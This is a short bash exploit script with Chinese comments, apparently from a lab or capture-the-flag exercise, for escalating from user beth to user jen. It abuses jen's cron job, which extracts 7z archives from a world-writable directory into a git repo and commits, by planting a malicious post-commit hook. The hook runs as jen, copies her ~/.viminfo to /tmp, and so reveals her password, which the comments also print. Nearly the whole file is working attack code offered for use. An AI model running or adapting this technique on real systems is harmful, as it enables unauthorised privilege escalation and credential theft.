#!/bin/bash
# beth -> jen：用 7z 夾帶 git post-commit hook 提權。
#
# jen 每分鐘的 cron（/home/jen/private/add.sh）會把她「全域可寫」目錄
# ~/public/repos/ 內的 7z 檔解壓進一個 git repo，再執行 git add + git commit。
# 由於解壓會覆蓋到剛 git init 出來的 repo，夾帶 .git/hooks/post-commit 的壓縮檔
# 會把 hook 安裝進去；隨後那行 git commit 便以 jen 身分執行該 hook。
# 這個 payload 偷出 jen 的 ~/.viminfo，其 vim 搜尋字串歷史洩漏 jen 密碼
# （binzpbeocnexoe）。
#
# 以 beth 身分在靶機上執行。
set -e

WORK=$(mktemp -d)
mkdir -p "$WORK/.git/hooks"
cat > "$WORK/.git/hooks/post-commit" <<'HOOK'
#!/bin/bash
id > /tmp/jen_proof 2>&1
cp /home/jen/.viminfo /tmp/jen_viminfo 2>/dev/null
chmod 644 /tmp/jen_proof /tmp/jen_viminfo 2>/dev/null
HOOK
chmod +x "$WORK/.git/hooks/post-commit"

( cd "$WORK" && 7za a -r /tmp/evil.7z .git >/dev/null )
cp /tmp/evil.7z /home/jen/public/repos/evil.7z

echo "[*] 壓縮檔已投放；等最多 60 秒讓 jen 的 cron 觸發，然後："
echo "    cat /tmp/jen_proof        # uid=1003(jen)"
echo "    grep -A2 'Search String' /tmp/jen_viminfo   # ?/binzpbeocnexoe"
